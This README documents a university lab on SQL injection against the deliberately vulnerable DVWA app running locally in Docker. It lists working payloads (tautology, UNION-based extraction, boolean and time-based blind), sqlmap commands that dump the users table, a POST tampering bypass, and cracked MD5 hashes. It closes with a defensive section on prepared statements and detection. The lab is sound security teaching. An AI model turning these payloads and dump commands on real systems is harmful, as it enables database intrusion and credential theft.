# TP 03: SQL Injection (SQLi) - End-to-End Exploitation and Defense in Depth on DVWA

This laboratory provides an end-to-end practical investigation of SQL Injection (SQLi) vulnerabilities (OWASP Top 10 - A03:2021: Injection) using the Damn Vulnerable Web Application (DVWA) decoupled across a multi-container Docker Compose architecture. The laboratory spans reconnaissance, error-based inference, in-band tautologies, UNION-based data extraction, metadata enumeration via `information_schema`, boolean and time-based blind SQLi, automated auditing via `sqlmap`, filter bypass mechanisms, and defensive architectural validation with PDO prepared statements.

---

## Lab Structure

```text
TP-03-sqli-dvwa/
├── README.md                          # Technical specification and laboratory documentation
├── docs/
│   ├── Atelier sqli dvwa.docx         # Official course assignment and laboratory guidelines
│   └── report.pdf                     # Comprehensive engineering report (22 pages)
└── dvwa/
    ├── docker-compose.yml             # Decoupled DVWA (PHP 8.1) and MariaDB 10.5 orchestration
    └── initdb/
        └── 01-init.sql                # Automated database privilege grant script for setup resets
```

### File Responsibilities

- **`README.md`**: Laboratory architecture, exploit vectors, payload references, defensive rationale, and execution instructions.
- **`docs/Atelier sqli dvwa.docx`**: Course specification defining learning objectives, practical milestones, and analytical questions.
- **`docs/report.pdf`**: Formal engineering report documenting experimental execution, query analysis, password hash cracking, and security synthesis.
- **`dvwa/docker-compose.yml`**: Production-grade local testbed running decoupled web and database tiers with healthchecks and persistent volumes.
- **`dvwa/initdb/01-init.sql`**: Automated SQL script granting necessary global privileges to the `dvwa` database user to permit table dropping and recreation via `setup.php`.

---

## Architecture & Deployment

### 1. Multi-Container Decoupled Architecture

The environment decouples the web application tier from the relational database management system (RDBMS) through an isolated Docker bridge network (`dvwa-net`):

```text
+-----------------------+              +-----------------------+
|       dvwa-web        |  Port 3306   |        dvwa-db        |
|  cytopia/dvwa:php-8.1 | -----------> |     mariadb:10.5      |
|  Host: 127.0.0.1:8080 |              |  Volume: dvwa_db_data |
+-----------------------+              +-----------------------+
           ^                                       ^
           |                                       |
    Browser / Client                       initdb/01-init.sql
   (HTTP Port 8080)                     (Global Privilege Grant)
```

- **Web Server (`dvwa-web`)**: Runs Apache 2.4 with PHP 8.1 (`cytopia/dvwa:php-8.1`). Configured with `PHP_DISPLAY_ERRORS=1` to allow diagnostic error inspection during initial testing stages.
- **Database Engine (`dvwa-db`)**: Runs MariaDB 10.5 (`mariadb:10.5`). Equipped with automated healthcheck probes (`mysqladmin ping`) to enforce ordered startup via `depends_on.condition: service_healthy`.
- **Automated Privilege Provisioning (`initdb/01-init.sql`)**: Mounts into `/docker-entrypoint-initdb.d/` to grant `ALL PRIVILEGES ON *.*` to `'dvwa'@'%'`. This resolves the common MariaDB permission failure where DVWA cannot drop and recreate databases during initialization.

### 2. Environment Configuration

Environment variables configured in `dvwa/docker-compose.yml`:

| Variable | Default Value | Description |
| :--- | :--- | :--- |
| `DVWA_PORT` | `8080` | Host port mapped to container port 80 |
| `SECURITY_LEVEL` | `low` | Initial vulnerability profile (`low`, `medium`, `high`, `impossible`) |
| `PHP_DISPLAY_ERRORS` | `1` | Enables verbose PHP and SQL exception output in HTTP responses |
| `MYSQL_ROOT_PASSWORD` | `rootpass` | Root administrative password for MariaDB |
| `MYSQL_DATABASE` | `dvwa` | Application database catalog |
| `MYSQL_USER` | `dvwa` | Application database service account |
| `MYSQL_PASSWORD` | `p@ssw0rd` | Application database service account password |

### 3. Execution & Initialization

#### Step 1: Start the Multi-Container Stack

```bash
cd labs/TP-03-sqli-dvwa/dvwa
docker compose up -d
```

#### Step 2: Initialize Database Schemas

1. Navigate to [http://localhost:8080](http://localhost:8080) in your browser.
2. Sign in with default credentials:
   - **Username:** `admin`
   - **Password:** `password`
3. Access [http://localhost:8080/setup.php](http://localhost:8080/setup.php), scroll to the bottom, and click **Create / Reset Database**.
4. Once redirected to `login.php`, authenticate again with `admin` / `password`.

#### Step 3: Set Security Level

1. In the left navigation menu, click **DVWA Security**.
2. Select **Low** and click **Submit**.

#### Step 4: Tear Down the Environment

```bash
# Stop containers while preserving database volume
docker compose down

# Stop containers and purge all database volumes
docker compose down -v
```

---

## Laboratory Exercises & Technical Methodology

### Phase 1: Reconnaissance & Syntax Breakage (Level: Low)

- **Target Endpoint:** `/vulnerabilities/sqli/`
- **Method:** `GET /vulnerabilities/sqli/?id=1&Submit=Submit`

#### Exercise 1: Nominal Query Behavior
Submitting `id=1` triggers the backend query:
```sql
SELECT first_name, last_name FROM users WHERE user_id = '1'
```
The server filters on primary key `user_id = 1` and returns:
- `First name: admin`
- `Surname: admin`

#### Exercise 2: Syntax Breakage & Error Analysis
Injecting a single quote `1'` triggers a MariaDB runtime exception:
```text
You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near ''1''' at line 1
```

**Technical Analysis:**
- The application executes raw string concatenation: `WHERE user_id = '$id'`.
- The injected quote closes the literal string early, leaving the trailing single quote supplied by the PHP script orphaned (`WHERE user_id = '1''`).
- **Intelligence Gained:**
  1. Identifies the exact DBMS engine (`MariaDB`) and version family, indicating supported dialect features (`information_schema`, `SLEEP()`, `#` comments).
  2. Confirms string quote delimiter wrapping (`'$id'`), establishing that input can break out of literal context using `'`.
  3. Confirms that verbose error logging is exposed directly to the client interface.

---

### Phase 2: In-Band Tautology Exploitation (Level: Low)

#### Exercise 3: Logic Subversion via Tautology
Injecting a tautological boolean expression:
```sql
1' OR '1'='1
```
Resulting query executed by the database:
```sql
SELECT first_name, last_name FROM users WHERE user_id = '1' OR '1'='1'
```

**Evaluation Logic:**
- The predicate `(user_id = '1') OR ('1' = '1')` evaluates to true ($\top$) for every row in the `users` table.
- The trailing quote supplied by PHP closes the second operand of `'1'='1'`.
- The database engine executes a full table scan and outputs all 5 registered user records.
- **Equivalent Payload with SQL Comments:**
  ```sql
  1' OR '1'='1' #
  ```
  The hash character (`#`) instructs MariaDB to treat everything up to the end of the line as a comment, stripping the original query's terminating quote. The standard SQL delimiter `-- ` (double hyphen followed by space) yields an identical bypass.

---

### Phase 3: UNION-Based Exfiltration & Cryptanalysis (Level: Low)

UNION-based exploitation requires adhering to SQL standards: the secondary query must project the exact same number of columns as the primary query, with compatible data types.

#### Exercise 4: Projection Arity Determination (`ORDER BY`)
Injecting ordinal sorting clauses to discover column count:
- `' ORDER BY 1 #` : Success (HTTP 200, nominal display)
- `' ORDER BY 2 #` : Success (HTTP 200, nominal display)
- `' ORDER BY 3 #` : Fails with error: `Unknown column '3' in 'order clause'`

**Result:** The original query projects exactly 2 columns (`first_name`, `last_name`).

#### Exercise 5: Probe Column Reflection Mapping
Injecting sentinel values to locate where output columns render in the HTML template:
```sql
' UNION SELECT 1, 2 #
```
By providing an empty primary identifier (`''`), the primary `SELECT` returns the empty set ($\emptyset$), forcing the secondary row synthesized by `UNION SELECT` to appear first:
- `First name: 1`
- `Surname: 2`

Column `1` maps to the `First name` field; column `2` maps to the `Surname` field.

#### Exercise 6: Schema Mapping via `information_schema`
1. **Enumerate Tables in the Active Database:**
   ```sql
   ' UNION SELECT table_name, table_schema FROM information_schema.tables #
   ```
   Locates the application database `dvwa` and identifies the table `users`.

2. **Enumerate Column Names of Table `users`:**
   ```sql
   ' UNION SELECT column_name, table_name FROM information_schema.columns WHERE table_name = 'users' #
   ```
   Exposes sensitive column attributes: `user_id`, `first_name`, `last_name`, `user`, `password`, `avatar`, `last_login`, and `failed_login`.

#### Exercise 7: Secret Extraction & Credential Decryption
Extracting usernames and password hashes from `dvwa.users`:
```sql
' UNION SELECT user, password FROM users #
```

**Exfiltrated Credentials & Cryptanalysis:**

| Username | Extracted MD5 Hash | Plaintext Password (Cracked) | Cryptanalysis Technique |
| :--- | :--- | :--- | :--- |
| `admin` | `5f4dcc3b5aa765d61d8327deb882cf99` | `password` | Precomputed lookup / Rainbow table |
| `gordonb` | `e99a18c428cb38d5f260853678922e03` | `abc` | Precomputed lookup / Rainbow table |
| `1337` | `8d3533d75ae2c3966d7e0d4fcc69216b` | `charley` | Precomputed lookup / Rainbow table |
| `pablo` | `0d107d09f5bbe40cade3de5c71e9e9b7` | `letmein` | Precomputed lookup / Rainbow table |
| `smithy` | `5f4dcc3b5aa765d61d8327deb882cf99` | `password` | Precomputed lookup / Rainbow table |

**Cryptographic Vulnerability Findings:**
- **Unsalted MD5:** DVWA stores passwords using unsalted MD5 hashes. Without a unique cryptographic salt, identical passwords generate identical hash digests (`admin` and `smithy` share `5f4dcc3b5aa765d61d8327deb882cf99`), enabling trivial cross-account pattern correlation.
- **Rainbow Table Reversal:** MD5 is computationally lightweight and non-adaptive. All hashes were reversed instantly using online precomputed hash tables (CrackStation).
- **Industrial Recommendation:** Passwords must be hashed using adaptive, salted functions with adjustable work factors: **Argon2id** (OWASP and ANSSI recommended standard) or **bcrypt** with a cost parameter $\ge 12$.

---

### Phase 4: Blind SQL Injection (Boolean & Time-Based)

- **Target Endpoint:** `/vulnerabilities/sqli_blind/`
- **Constraint:** The endpoint suppresses all SQL errors and data records, returning only two application states:
  - `User ID exists in the database.`
  - `User ID is MISSING from the database.`

#### Exercise 8: Boolean Blind Inference
Testing binary conditions against application response state:
- **True Condition:** `1' AND '1'='1` -> `User ID exists in the database.`
- **False Condition:** `1' AND '1'='2` -> `User ID is MISSING from the database.`

Because `user_id = '1'` exists, the overall `WHERE` clause evaluates to true only when the injected predicate evaluates to true.

#### Exercise 9: Character-by-Character Exfiltration
Using `SUBSTRING()` and binary search (or character matching) to extract strings sequentially:
```sql
1' AND SUBSTRING((SELECT user FROM users LIMIT 0,1), 1, 1) = 'a' #
```
The server returns `exists`, proving the first letter of the first username is `'a'`. Iterating through positions and character ranges extracts arbitrary data without any direct output channel.

#### Exercise 10: Time-Based Blind Inference (Side-Channel Latency)
When an application returns identical response bodies regardless of boolean truth values, attackers utilize side-channel timing delays via `SLEEP()`:
```sql
1' AND SLEEP(5) #
```
The database executes `SLEEP(5)`, introducing a verifiable 5-second network round-trip delay.

**Conditional Time-Based Exfiltration:**
```sql
1' AND IF(SUBSTRING(user(), 1, 1) = 'r', SLEEP(5), 0) #
```
The server pauses for 5 seconds if the condition is true, and returns immediately if false.

---

### Phase 5: Automated Offensive Auditing with `sqlmap`

`sqlmap` automates injection detection, fingerprinting, and database exfiltration over HTTP.

#### Commands Executed

```bash
# 1. Enumerate available databases (requires authenticated session cookies)
sqlmap -u "http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=36ddb357fb3f82eaddd12831f409c359; security=low" \
  --batch --dbs

# 2. Enumerate tables inside the 'dvwa' catalog
sqlmap -u "http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=36ddb357fb3f82eaddd12831f409c359; security=low" \
  --batch --tables -D dvwa

# 3. Dump and crack all records from table 'users'
sqlmap -u "http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=36ddb357fb3f82eaddd12831f409c359; security=low" \
  --batch --dump -D dvwa -T users
```

#### Significance of Session Cookies
Without the `PHPSESSID` cookie, DVWA redirects unauthenticated HTTP requests (HTTP 302 Found) to `login.php`. If `sqlmap` executes without `--cookie`, it only assesses the login page and erroneously reports that parameter `id` is not injectable. Supplying `security=low` ensures that requests are processed under the intended security level.

---

### Phase 6: Medium Security Level Bypass & Code Analysis

#### Medium Security Bypass
In DVWA Security, setting the level to **Medium** introduces two defensive measures:
1. The text input field is replaced with an HTML dropdown `<select>`.
2. The form submits via HTTP `POST` instead of `GET`.

**Bypass Execution:**
The client-side dropdown restriction is bypassed by intercepting the POST request in Burp Suite and tampering with the request body:
```http
POST /vulnerabilities/sqli/ HTTP/1.1
Host: localhost:8080
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=...; security=medium

id=1 OR 1=1&Submit=Submit
```
The server returns all user records.

**Vulnerability Root Cause Analysis:**
The backend PHP implementation in Medium:
```php
$id = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $_POST['id']);
$query = "SELECT first_name, last_name FROM users WHERE user_id = $id;";
```
- **Unquoted SQL Variable:** The variable `$id` is not enclosed in quotation marks in the SQL query (`WHERE user_id = $id`).
- **Filter Ineffectiveness:** The function `mysqli_real_escape_string()` only escapes special characters such as `'`, `"`, `\0`, and `\n`. Because the numeric payload `1 OR 1=1` contains no quotation marks, it passes through the filter unmodified.
- **Client-Side Control Failure:** HTML controls (`<select>`, `readonly`, JavaScript validation) provide zero security assurance because raw HTTP requests are fully controllable by the client.

---

## Comparative Security Matrix & Code Auditing

| Level | Defensive Mechanism Implemented | Vulnerable? | Technical Bypass Rationale |
| :--- | :--- | :--- | :--- |
| **Low** | None: raw concatenation of string parameter into SQL query (`WHERE user_id = '$id'`). | **Yes** | Trivial breakout via quotation mark (`' OR '1'='1`). |
| **Medium** | Server-side `mysqli_real_escape_string()`, unquoted variable, client-side `<select>` dropdown. | **Yes** | Numeric payload without quotes (`1 OR 1=1`) submitted via POST request tampering. |
| **High** | Query constrained with `LIMIT 1`, input submitted via modal/session parameter. | **Yes** | SQL comment character (`#` or `-- `) truncates the query, stripping the `LIMIT 1` clause. |
| **Impossible** | PDO Prepared Statements with bound parameters (`$pdo->prepare()`) and `is_numeric()` type checking. | **No** | Total structural immunity; user input is treated strictly as scalar data. |

---

## Defensive Engineering & Architectural Synthesis

### 1. Architectural Superiority of Prepared Statements

Only the **Impossible** level provides true security because it addresses the vulnerability at the parser level:

```php
$stmt = $pdo->prepare('SELECT first_name, last_name FROM users WHERE user_id = :id');
$stmt->execute(['id' => $id]);
```

The database executes the statement in two strictly disjoint phases:
1. **Compilation Phase (Abstract Syntax Tree Creation):** The RDBMS receives the query template containing parameter placeholders (`:id`). The SQL parser compiles and optimizes the execution plan and Abstract Syntax Tree (AST), freezing the syntactic structure.
2. **Data Binding Phase:** User input is transmitted across a separate binary data protocol and bound directly to memory registers. The input is never evaluated by the SQL lexical analyzer.

Even if an attacker submits `1' OR '1'='1`, the database treats the entire string as a literal scalar value and searches for a user whose `user_id` string exactly equals `1' OR '1'='1`.

### 2. Refutation: "Disabling SQL Errors Prevents SQL Injection"

Disabling SQL error messages (`display_errors = Off`) merely removes the most convenient diagnostic channel (in-band error reporting). It does not alter query compilation or database execution logic. As proven in Exercises 8, 9, and 10:
- **Boolean Blind SQLi** extracts records using binary application state differences (`exists` vs `MISSING`).
- **Time-Based Blind SQLi** exfiltrates data using response latency (`SLEEP()`).

Neither blind technique relies on error output, rendering error suppression purely cosmetic.

### 3. Detection Difficulty Hierarchy (Defender's Perspective)

Ranking injection techniques from easiest to hardest to detect across SIEM, WAF, and APM systems:

1. **`sqlmap` (Easiest to Detect):** Generates immense log volume, high request velocity (hundreds of requests/sec), predictable default User-Agent headers, bursts of 4xx/5xx status codes, and systematic probing of diagnostic SQL functions.
2. **In-Band Tautology:** Readily flagged by basic WAF signatures inspecting for obvious operators (`OR '1'='1'`) and produces obvious volumetric anomalies (HTTP response size surges due to full table returns).
3. **UNION-Based SQLi:** Detectable by signature inspection rules scanning for `UNION SELECT` sequences and queries targeting `information_schema`.
4. **Time-Based Blind SQLi:** Harder to detect via static URL inspection, but produces prominent spikes in application latency and slow-query database logs caused by `SLEEP()` thread blocking.
5. **Boolean Blind SQLi (Hardest to Detect):** When executed slowly with randomized delays, each query returns HTTP 200 OK, produces standard payload sizes, avoids exotic SQL functions, and mimics regular user navigation.

---

## Technology Stack

- **Container Engine:** Docker CE / Docker Compose
- **Web Application Stack:** Apache 2.4, PHP 8.1 (`cytopia/dvwa:php-8.1`)
- **Database Management System:** MariaDB 10.5 (`mariadb:10.5`)
- **Offensive Security Tools:** PortSwigger Burp Suite Community Edition, `sqlmap`, cURL
- **Hash Analysis:** CrackStation (Rainbow tables, MD5 dictionary lookups)

---

## Deliverables & References

- **[Laboratory Assignment (DOCX)](./docs/Atelier%20sqli%20dvwa.docx)**
- **[Comprehensive Technical Report (PDF - 22 Pages)](./docs/report.pdf)**
- **[Docker Compose Configuration](./dvwa/docker-compose.yml)**
- **[Database Initialization Script](./dvwa/initdb/01-init.sql)**

---

## Author

- **Author:** Youssef Fellah ([ind4x_](https://github.com/ind4x))
- **Institution:** Mundiapolis University, Engineering Cycle (3ACI INFO GL)
- **Module:** Information Systems Security & Cybersecurity
- **Supervising Professor:** Prof. Saad Khoudali
